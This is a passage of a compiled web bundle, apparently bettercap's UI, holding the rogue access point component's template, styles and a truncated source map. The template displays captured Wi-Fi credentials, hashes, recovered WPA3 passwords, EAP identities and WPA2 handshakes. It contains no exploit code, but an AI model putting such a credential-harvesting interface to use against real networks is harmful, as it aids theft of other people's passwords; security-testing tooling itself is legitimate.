btn-link rogue-secret-btn\" (click)=\"toggleReveal(secretKey('cred', i, 'password'))\" ngbTooltip=\"Show/hide password\">\n                  <i class=\"fas\" [ngClass]=\"isRevealed(secretKey('cred', i, 'password')) ? 'fa-eye-slash' : 'fa-eye'\"></i>\n                </button>\n                <button *ngIf=\"c.password\" type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"copy(c.password, 'password')\" ngbTooltip=\"Copy password\">\n                  <i class=\"fas fa-copy\"></i>\n                </button>\n              </td>\n              <td class=\"nowrap\">\n                <span class=\"mono\">{{ secretDisplay(c.hash, secretKey('cred', i, 'hash')) }}</span>\n                <button *ngIf=\"c.hash\" type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"toggleReveal(secretKey('cred', i, 'hash'))\" ngbTooltip=\"Show/hide hash\">\n                  <i class=\"fas\" [ngClass]=\"isRevealed(secretKey('cred', i, 'hash')) ? 'fa-eye-slash' : 'fa-eye'\"></i>\n                </button>\n                <button *ngIf=\"c.hash\" type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"copy(c.hash, 'hash')\" ngbTooltip=\"Copy hash\">\n                  <i class=\"fas fa-copy\"></i>\n                </button>\n              </td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.identities.length > 0\">\n      <h5><i class=\"fas fa-id-badge\"></i> EAP identities <span class=\"badge badge-warning\">{{ snapshot.findings.identities.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead>\n            <tr>\n              <th>Client</th>\n              <th>SSID</th>\n              <th>Identity</th>\n              <th>Kind</th>\n            </tr>\n          </thead>\n          <tbody>\n            <tr *ngFor=\"let id of snapshot.findings.identities\">\n              <td class=\"nowrap mono\">{{ id.client }}</td>\n              <td>{{ id.ssid || '-' }}</td>\n              <td>{{ id.identity || '-' }}</td>\n              <td>\n                <span *ngIf=\"id.inner\" class=\"badge badge-info\">inner</span>\n                <span *ngIf=\"!id.inner\" class=\"badge badge-secondary\">outer</span>\n              </td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.wpa3.length > 0\">\n      <h5><i class=\"fas fa-lock-open\"></i> WPA3 SAE passwords recovered <span class=\"badge badge-danger\">{{ snapshot.findings.wpa3.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead>\n            <tr>\n              <th>Client</th>\n              <th>Password</th>\n            </tr>\n          </thead>\n          <tbody>\n            <tr *ngFor=\"let w of snapshot.findings.wpa3; let i = index\">\n              <td class=\"nowrap mono\">{{ w.client }}</td>\n              <td class=\"nowrap\">\n                <span class=\"mono\">{{ secretDisplay(w.password, secretKey('wpa3', i, 'password')) }}</span>\n                <button type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"toggleReveal(secretKey('wpa3', i, 'password'))\" ngbTooltip=\"Show/hide password\">\n                  <i class=\"fas\" [ngClass]=\"isRevealed(secretKey('wpa3', i, 'password')) ? 'fa-eye-slash' : 'fa-eye'\"></i>\n                </button>\n                <button type=\"button\" class=\"btn btn-sm btn-link rogue-secret-btn\" (click)=\"copy(w.password, 'password')\" ngbTooltip=\"Copy password\">\n                  <i class=\"fas fa-copy\"></i>\n                </button>\n              </td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.bypasses.length > 0\">\n      <h5><i class=\"fas fa-shield-alt\"></i> PEAP TLV bypasses <span class=\"badge badge-danger\">{{ snapshot.findings.bypasses.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead><tr><th>Client</th><th>SSID</th></tr></thead>\n          <tbody>\n            <tr *ngFor=\"let b of snapshot.findings.bypasses\">\n              <td class=\"nowrap mono\">{{ b.client }}</td>\n              <td>{{ b.ssid || '-' }}</td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.passpoint.length > 0\">\n      <h5><i class=\"fas fa-globe\"></i> Passpoint / ANQP queries <span class=\"badge badge-warning\">{{ snapshot.findings.passpoint.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead><tr><th>Client (global MAC)</th><th>ANQP info IDs</th></tr></thead>\n          <tbody>\n            <tr *ngFor=\"let p of snapshot.findings.passpoint\">\n              <td class=\"nowrap mono\">{{ p.client }}</td>\n              <td>{{ joinIds(p.info_ids) }}</td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.handshakes.length > 0\">\n      <h5><i class=\"fas fa-handshake\"></i> WPA2 handshakes <span class=\"badge badge-danger\">{{ snapshot.findings.handshakes.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead>\n            <tr>\n              <th>Station</th>\n              <th>AP</th>\n              <th>File</th>\n              <th>Type</th>\n              <th width=\"1%\">Actions</th>\n            </tr>\n          </thead>\n          <tbody>\n            <tr *ngFor=\"let h of snapshot.findings.handshakes\">\n              <td class=\"nowrap mono\">{{ h.station }}</td>\n              <td class=\"nowrap mono\">{{ h.ap }}</td>\n              <td class=\"mono small\">{{ h.file || '-' }}</td>\n              <td>\n                <span *ngIf=\"h.full\" class=\"badge badge-danger\">full</span>\n                <span *ngIf=\"!h.full && h.half\" class=\"badge badge-warning\">half</span>\n              </td>\n              <td class=\"nowrap\">\n                <button *ngIf=\"h.file\" type=\"button\" class=\"btn btn-sm btn-outline-secondary btn-action\" (click)=\"copy(h.file, 'handshake path')\" ngbTooltip=\"Copy path\">\n                  <i class=\"fas fa-copy\"></i>\n                </button>\n                <button *ngIf=\"h.file\" type=\"button\" class=\"btn btn-sm btn-outline-info btn-action\" (click)=\"downloadHandshake(h.file)\" ngbTooltip=\"Download capture\">\n                  <i class=\"fas fa-download\"></i>\n                </button>\n              </td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n\n    <div class=\"rogue-finding-card\" *ngIf=\"snapshot.findings.leases.length > 0\">\n      <h5><i class=\"fas fa-ip\"></i> DHCP leases <span class=\"badge badge-secondary\">{{ snapshot.findings.leases.length }}</span></h5>\n      <div class=\"table-responsive\">\n        <table class=\"table table-sm table-dark rogue-table\">\n          <thead><tr><th>Client</th><th>IP</th><th>AP</th></tr></thead>\n          <tbody>\n            <tr *ngFor=\"let l of snapshot.findings.leases\">\n              <td class=\"nowrap mono\">{{ l.client }}</td>\n              <td class=\"nowrap\">{{ l.ip }}</td>\n              <td class=\"nowrap mono\">{{ l.ap || '-' }}</td>\n            </tr>\n          </tbody>\n        </table>\n      </div>\n    </div>\n  </ng-template>\n\n</div>\n"

/***/ }),

/***/ "./src/app/components/rogue-ap/rogue-ap.component.scss":
/*!*************************************************************!*\
  !*** ./src/app/components/rogue-ap/rogue-ap.component.scss ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ":host {\n  display: block;\n  color: #ddd;\n}\n\n.rogue-ap {\n  padding: 5px 0 20px 0;\n}\n\n.rogue-header {\n  margin-bottom: 12px;\n}\n\n.rogue-header h4 {\n  font-size: 1.1rem;\n  margin: 0;\n}\n\n.rogue-alert {\n  font-size: 0.85rem;\n  padding: 0.5rem 0.75rem;\n  margin-bottom: 10px;\n}\n\n.rogue-alert .close {\n  color: #fff;\n  font-size: 1.1rem;\n  padding: 0 0.25rem;\n  opacity: 0.7;\n}\n\n.rogue-presets {\n  display: grid;\n  grid-template-columns: repeat(auto-fill, minmax(190px, 1fr));\n  gap: 8px;\n  margin-bottom: 14px;\n}\n\n.preset-card {\n  text-align: left;\n  background-color: #313539;\n  border: 1px solid #212529;\n  color: #ddd;\n  padding: 8px 10px;\n  border-radius: 3px;\n  cursor: pointer;\n  line-height: 1.25;\n  transition: background-color 0.15s, border-color 0.15s;\n}\n\n.preset-card strong {\n  display: block;\n  font-size: 0.82rem;\n  color: #fff;\n  margin-bottom: 3px;\n}\n\n.preset-card small {\n  display: block;\n  font-size: 0.72rem;\n  color: #9aa0a6;\n}\n\n.preset-card:hover:not(:disabled) {\n  background-color: #3c4247;\n  border-color: #6c757d;\n}\n\n.preset-card:disabled {\n  opacity: 0.45;\n  cursor: default;\n}\n\n.rogue-section {\n  background-color: #313539;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  padding: 10px 12px;\n  margin-bottom: 10px;\n}\n\n.rogue-section h5 {\n  font-size: 0.9rem;\n  color: #fff;\n  margin-bottom: 8px;\n}\n\n.rogue-section h5 i {\n  color: #95D855;\n  margin-right: 4px;\n}\n\n.rogue-section label {\n  font-size: 0.78rem;\n  color: #cfd3d8;\n  margin-bottom: 3px;\n}\n\n.rogue-section .form-text {\n  font-size: 0.7rem;\n  color: #9aa0a6;\n}\n\n.rogue-section .param-input {\n  background-color: #333;\n  border: 1px solid #353535;\n  color: #ccc;\n  font-size: 0.8rem;\n}\n\n.rogue-checks .form-check {\n  margin-right: 12px;\n  margin-bottom: 2px;\n}\n\n.rogue-checks .form-check-label {\n  font-size: 0.78rem;\n  color: #cfd3d8;\n  cursor: pointer;\n}\n\n.rogue-preflight {\n  background-color: #313539;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  padding: 10px 12px;\n  margin-bottom: 10px;\n}\n\n.rogue-preflight h5 {\n  font-size: 0.9rem;\n  color: #fff;\n  margin-bottom: 8px;\n}\n\n.rogue-preflight h5 i {\n  color: #17a2b8;\n  margin-right: 4px;\n}\n\n.rogue-preflight .form-check-label {\n  font-size: 0.78rem;\n  color: #cfd3d8;\n  cursor: pointer;\n}\n\n.rogue-preflight .preflight-row {\n  font-size: 0.78rem;\n  padding: 2px 0;\n  display: flex;\n  align-items: baseline;\n  flex-wrap: wrap;\n}\n\n.rogue-preflight .preflight-row i {\n  width: 16px;\n  margin-right: 3px;\n}\n\n.rogue-preflight .preflight-row .preflight-label {\n  color: #fff;\n  margin-right: 5px;\n}\n\n.rogue-preflight .preflight-row .preflight-detail {\n  color: #9aa0a6;\n}\n\n.rogue-preflight .preflight-ok i {\n  color: #28a745;\n}\n\n.rogue-preflight .preflight-warn i {\n  color: #ffc107;\n}\n\n.rogue-preflight .preflight-error i {\n  color: #dc3545;\n}\n\n.rogue-validation {\n  font-size: 0.78rem;\n  padding: 0.5rem 0.75rem;\n}\n\n.rogue-validation ul {\n  margin-top: 4px;\n}\n\n.rogue-preview {\n  background-color: #212529;\n  border: 1px solid #212529;\n  padding: 8px 10px;\n  margin-bottom: 10px;\n}\n\n.rogue-preview pre {\n  margin: 0;\n  color: #95D855;\n  font-size: 0.75rem;\n  white-space: pre-wrap;\n  word-break: break-all;\n  max-height: 220px;\n  overflow-y: auto;\n}\n\n.rogue-actions {\n  display: flex;\n  align-items: center;\n  flex-wrap: wrap;\n  gap: 8px;\n  margin-bottom: 10px;\n}\n\n.rogue-last-findings {\n  margin-top: 10px;\n}\n\n.rogue-status-card {\n  display: flex;\n  justify-content: space-between;\n  align-items: center;\n  flex-wrap: wrap;\n  background-color: #1f2428;\n  border: 1px solid #28a745;\n  border-radius: 3px;\n  padding: 10px 12px;\n  margin-bottom: 6px;\n}\n\n.rogue-status-card .rogue-status-main {\n  display: flex;\n  align-items: center;\n  flex-wrap: wrap;\n  gap: 8px;\n}\n\n.rogue-status-card .rogue-ssid {\n  font-size: 1rem;\n  color: #fff;\n}\n\n.rogue-status-card .rogue-status-actions {\n  display: flex;\n  gap: 6px;\n}\n\n.rogue-status-meta {\n  display: flex;\n  flex-wrap: wrap;\n  gap: 4px 14px;\n  font-size: 0.75rem;\n  color: #9aa0a6;\n  background-color: #313539;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  padding: 6px 12px;\n  margin-bottom: 10px;\n}\n\n.rogue-status-meta strong {\n  color: #cfd3d8;\n  font-weight: 600;\n}\n\n.rogue-tabs {\n  border-bottom: 1px solid #212529;\n  margin-bottom: 10px;\n}\n\n.rogue-tabs .nav-link {\n  color: #aaa;\n  font-size: 0.8rem;\n  border: 0;\n  background: transparent;\n  padding: 6px 10px;\n  cursor: pointer;\n}\n\n.rogue-tabs .nav-link:hover {\n  color: #fff;\n}\n\n.rogue-tabs .nav-link.active {\n  color: #fff;\n  background-color: #313539;\n  border: 1px solid #212529;\n  border-bottom-color: transparent;\n}\n\n.rogue-tabs .nav-link .badge {\n  margin-left: 4px;\n}\n\n.rogue-tab-content {\n  min-height: 220px;\n}\n\n.rogue-table {\n  font-size: 0.78rem;\n  margin-bottom: 8px;\n}\n\n.rogue-table th {\n  color: #bbb;\n  font-weight: 600;\n  font-size: 0.72rem;\n  text-transform: uppercase;\n  border-top: 0;\n  vertical-align: middle;\n}\n\n.rogue-table td {\n  vertical-align: middle;\n}\n\n.rogue-copy {\n  color: #95D855 !important;\n  font-weight: 600;\n  text-decoration: none !important;\n  padding: 0;\n  font-size: 0.78rem;\n}\n\n.rogue-secret-btn {\n  color: #95D855 !important;\n  padding: 0 3px;\n  font-size: 0.75rem;\n  vertical-align: middle;\n  text-decoration: none !important;\n}\n\n.rogue-finding-card {\n  background-color: #313539;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  padding: 8px 10px;\n  margin-bottom: 10px;\n}\n\n.rogue-finding-card h5 {\n  font-size: 0.85rem;\n  color: #fff;\n  margin-bottom: 6px;\n}\n\n.rogue-finding-card h5 i {\n  color: #95D855;\n  margin-right: 4px;\n}\n\n.rogue-empty-findings {\n  color: #9aa0a6;\n  text-align: center;\n  padding: 25px 10px;\n  background-color: #313539;\n  border: 1px dashed #212529;\n  border-radius: 3px;\n}\n\n.rogue-empty-findings i {\n  margin-right: 5px;\n}\n\n.rogue-running-config-note {\n  background-color: #2b3035;\n  border-left: 3px solid #17a2b8;\n  padding: 6px 10px;\n  font-size: 0.78rem;\n  color: #cfd3d8;\n  margin-bottom: 10px;\n}\n\n.rogue-running-config-note i {\n  color: #17a2b8;\n  margin-right: 4px;\n}\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi9ob21lL2V2aWxzb2NrZXQvTGFiL2JldHRlcmNhcC91aS9zcmMvYXBwL2NvbXBvbmVudHMvcm9ndWUtYXAvcm9ndWUtYXAuY29tcG9uZW50LnNjc3MiLCJzcmMvYXBwL2NvbXBvbmVudHMvcm9ndWUtYXAvcm9ndWUtYXAuY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBSUE7RUFDSSxjQUFBO0VBQ0EsV0FBQTtBQ0hKOztBRE1BO0VBQ0kscUJBQUE7QUNISjs7QURNQTtFQUNJLG1CQUFBO0FDSEo7O0FESUk7RUFDSSxpQkFBQTtFQUNBLFNBQUE7QUNGUjs7QURNQTtFQUNJLGtCQUFBO0VBQ0EsdUJBQUE7RUFDQSxtQkFBQTtBQ0hKOztBRElJO0VBQ0ksV0FBQTtFQUNBLGlCQUFBO0VBQ0Esa0JBQUE7RUFDQSxZQUFBO0FDRlI7O0FETUE7RUFDSSxhQUFBO0VBQ0EsNERBQUE7RUFDQSxRQUFBO0VBQ0EsbUJBQUE7QUNISjs7QURNQTtFQUNJLGdCQUFBO0VBQ0EseUJBMUNNO0VBMkNOLHlCQUFBO0VBQ0EsV0FBQTtFQUNBLGlCQUFBO0VBQ0Esa0JBQUE7RUFDQSxlQUFBO0VBQ0EsaUJBQUE7RUFDQSxzREFBQTtBQ0hKOztBREtJO0VBQ0ksY0FBQTtFQUNBLGtCQUFBO0VBQ0EsV0FBQTtFQUNBLGtCQUFBO0FDSFI7O0FETUk7RUFDSSxjQUFBO0VBQ0Esa0JBQUE7RUFDQSxjQTNESTtBQ3VEWjs7QURPSTtFQUNJLHlCQUFBO0VBQ0EscUJBQUE7QUNMUjs7QURRSTtFQUNJLGFBQUE7RUFDQSxlQUFBO0FDTlI7O0FEVUE7RUFDSSx5QkE1RU07RUE2RU4seUJBQUE7RUFDQSxrQkFBQTtFQUNBLGtCQUFBO0VBQ0EsbUJBQUE7QUNQSjs7QURTSTtFQUNJLGlCQUFBO0VBQ0EsV0FBQTtFQUNBLGtCQUFBO0FDUFI7O0FEUVE7RUFDSSxjQUFBO0VBQ0EsaUJBQUE7QUNOWjs7QURVSTtFQUNJLGtCQUFBO0VBQ0EsY0FBQTtFQUNBLGtCQUFBO0FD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LGtCQUFBO0VBQ0EsaUJBQUE7RUFDQSxtQkFBQTtBQ3pCSjs7QUQyQkk7RUFDSSxrQkFBQTtFQUNBLFdBQUE7RUFDQSxrQkFBQTtBQ3pCUjs7QUQwQlE7RUFDSSxjQUFBO0VBQ0EsaUJBQUE7QUN4Qlo7O0FENkJBO0VBQ0ksY0FyVlE7RUFzVlIsa0JBQUE7RUFDQSxrQkFBQTtFQUNBLHlCQTFWTTtFQTJWTiwwQkFBQTtFQUNBLGtCQUFBO0FDMUJKOztBRDJCSTtFQUNJLGlCQUFBO0FDekJSOztBRDZCQTtFQUNJLHlCQUFBO0VBQ0EsOEJBQUE7RUFDQSxpQkFBQTtFQUNBLGtCQUFBO0VBQ0EsY0FBQTtFQUNBLG1CQUFBO0FDMUJKOztBRDJCSTtFQUNJLGNBQUE7RUFDQSxpQkFBQTtBQ3pCUiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvcm9ndWUtYXAvcm9ndWUtYXAuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIkcGFuZWxCZzogIzMxMzUzOTtcbiRwYW5lbEJvcmRlcjogIzIxMjUyOTtcbiR0ZXh0TXV0ZWQ6ICM5YWEwYTY7XG5cbjpob3N0IHtcbiAgICBkaXNwbGF5OiBibG9jaztcbiAgICBjb2xvcjogI2RkZDtcbn1cblxuLnJvZ3VlLWFwIHtcbiAgICBwYWRkaW5nOiA1cHggMCAyMHB4IDA7XG59XG5cbi5yb2d1ZS1oZWFkZXIge1xuICAgIG1hcmdpbi1ib3R0b206IDEycHg7XG4gICAgaDQge1xuICAgICAgICBmb250LXNpemU6IDEuMXJlbTtcbiAgICAgICAgbWFyZ2luOiAwO1xuICAgIH1cbn1cblxuLnJvZ3VlLWFsZXJ0IHtcbiAgICBmb250LXNpemU6IC44NXJlbTtcbiAgICBwYWRkaW5nOiAuNXJlbSAuNzVyZW07XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcbiAgICAuY2xvc2Uge1xuICAgICAgICBjb2xvcjogI2ZmZjtcbiAgICAgICAgZm9udC1zaXplOiAxLjFyZW07XG4gICAgICAgIHBhZGRpbmc6IDAgLjI1cmVtO1xuICAgICAgICBvcGFjaXR5OiAuNztcbiAgICB9XG59XG5cbi5yb2d1ZS1wcmVzZXRzIHtcbiAgICBkaXNwbGF5OiBncmlkO1xuICAgIGdyaWQtdGVtcGxhdGUtY29sdW1uczogcmVwZWF0KGF1dG8tZmlsbCwgbWlubWF4KDE5MHB4LCAxZnIpKTtcbiAgICBnYXA6IDhweDtcbiAgICBtYXJnaW4tYm90dG9tOiAxNHB4O1xufVxuXG4ucHJlc2V0LWNhcmQge1xuICAgIHRleHQtYWxpZ246IGxlZnQ7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogJHBhbmVsQmc7XG4gICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgIGNvbG9yOiAjZGRkO1xuICAgIHBhZGRpbmc6IDhweCAxMHB4O1xuICAgIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgICBjdXJzb3I6IHBvaW50ZXI7XG4gICAgbGluZS1oZWlnaHQ6IDEuMjU7XG4gICAgdHJhbnNpdGlvbjogYmFja2dyb3VuZC1jb2xvciAuMTVzLCBib3JkZXItY29sb3IgLjE1cztcblxuICAgIHN0cm9uZyB7XG4gICAgICAgIGRpc3BsYXk6IGJsb2NrO1xuICAgICAgICBmb250LXNpemU6IC44MnJlbTtcbiAgICAgICAgY29sb3I6ICNmZmY7XG4gICAgICAgIG1hcmdpbi1ib3R0b206IDNweDtcbiAgICB9XG5cbiAgICBzbWFsbCB7XG4gICAgICAgIGRpc3BsYXk6IGJsb2NrO1xuICAgICAgICBmb250LXNpemU6IC43MnJlbTtcbiAgICAgICAgY29sb3I6ICR0ZXh0TXV0ZWQ7XG4gICAgfVxuXG4gICAgJjpob3Zlcjpub3QoOmRpc2FibGVkKSB7XG4gICAgICAgIGJhY2tncm91bmQtY29sb3I6ICMzYzQyNDc7XG4gICAgICAgIGJvcmRlci1jb2xvcjogIzZjNzU3ZDtcbiAgICB9XG5cbiAgICAmOmRpc2FibGVkIHtcbiAgICAgICAgb3BhY2l0eTogLjQ1O1xuICAgICAgICBjdXJzb3I6IGRlZmF1bHQ7XG4gICAgfVxufVxuXG4ucm9ndWUtc2VjdGlvbiB7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogJHBhbmVsQmc7XG4gICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgICBwYWRkaW5nOiAxMHB4IDEycHg7XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcblxuICAgIGg1IHtcbiAgICAgICAgZm9udC1zaXplOiAuOXJlbTtcbiAgICAgICAgY29sb3I6ICNmZmY7XG4gICAgICAgIG1hcmdpbi1ib3R0b206IDhweDtcbiAgICAgICAgaSB7XG4gICAgICAgICAgICBjb2xvcjogIzk1RDg1NTtcbiAgICAgICAgICAgIG1hcmdpbi1yaWdodDogNHB4O1xuICAgICAgICB9XG4gICAgfVxuXG4gICAgbGFiZWwge1xuICAgICAgICBmb250LXNpemU6IC43OHJlbTtcbiAgICAgICAgY29sb3I6ICNjZmQzZDg7XG4gICAgICAgIG1hcmdpbi1ib3R0b206IDNweDtcbiAgICB9XG5cbiAgICAuZm9ybS10ZXh0IHtcbiAgICAgICAgZm9udC1zaXplOiAuN3JlbTtcbiAgICAgICAgY29sb3I6ICR0ZXh0TXV0ZWQ7XG4gICAgfVxuXG4gICAgLnBhcmFtLWlucHV0IHtcbiAgICAgICAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgICAgICAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcbiAgICAgICAgY29sb3I6ICNjY2M7XG4gICAgICAgIGZvbnQtc2l6ZTogLjhyZW07XG4gICAgfVxufVxuXG4ucm9ndWUtY2hlY2tzIHtcbiAgICAuZm9ybS1jaGVjayB7XG4gICAgICAgIG1hcmdpbi1yaWdodDogMTJweDtcbiAgICAgICAgbWFyZ2luLWJvdHRvbTogMnB4O1xuICAgIH1cbiAgICAuZm9ybS1jaGVjay1sYWJlbCB7XG4gICAgICAgIGZvbnQtc2l6ZTogLjc4cmVtO1xuICAgICAgICBjb2xvcjogI2NmZDNkODtcbiAgICAgICAgY3Vyc29yOiBwb2ludGVyO1xuICAgIH1cbn1cblxuLnJvZ3VlLXByZWZsaWdodCB7XG4gICAgYmFja2dyb3VuZC1jb2xvcjogJHBhbmVsQmc7XG4gICAgYm9yZGVyOiAxcHggc29saWQgJHBhbmVsQm9yZGVyO1xuICAgIGJvcmRlci1yYWRpdXM6IDNweDtcbiAgICBwYWRkaW5nOiAxMHB4IDEycHg7XG4gICAgbWFyZ2luLWJvdHRvbTogMTBweDtcblxuICAgIGg1IHtcbiAgICAgICAgZm9udC1zaXplOiAuOXJlbTtcbiAgICAgICAgY29sb3I6ICNmZmY7XG4gICAgICAgIG1hcmdpbi1ib3R0b206IDhweDtcbiAgICAgICAgaSB7XG4gICAgICAgICAgICBjb2xvcjogIzE3YTJiODtcbiAgICAgICAgICAgIG1hcmdpbi1yaWdodDogNHB4O1xuICAgICAgICB9XG4gICAgfVxuXG4gICAgLmZvcm0tY2hlY2stbGFiZWwge1xuICAgICAgICBmb250LXNpemU6IC43OHJlbTtcbiAgICAgICAgY29sb3I6ICNjZmQzZDg7XG4gICAgICAgIGN1cnNvcjogcG9pbnRlcjtcbiAgICB9XG5cbiAgICAucHJlZmxpZ2h0LXJvdyB7XG4gICAgICAgIGZvbnQtc2l6ZTogLjc4cmVtO1xuICAgICAgICBwYWRkaW5nOiAycHggMDtcbiAgICAgICAgZGlzcGxheTogZmxleDtcbiAgICAgICAgYWxpZ24taXRlbXM6IGJhc2VsaW5lO1xuICAgICAgICBmbGV4LXdyYXA6IHdyYXA7XG4gICAgICAgIGkge1xuICAgICAgICAgICAgd2lkdGg6IDE2cHg7XG4gICAgICAgICAgICBtYXJnaW4tcmlnaHQ6IDNweDtcbiAgICAgICAgfVxuICAgICAgICAucHJlZmxpZ2h0LWxh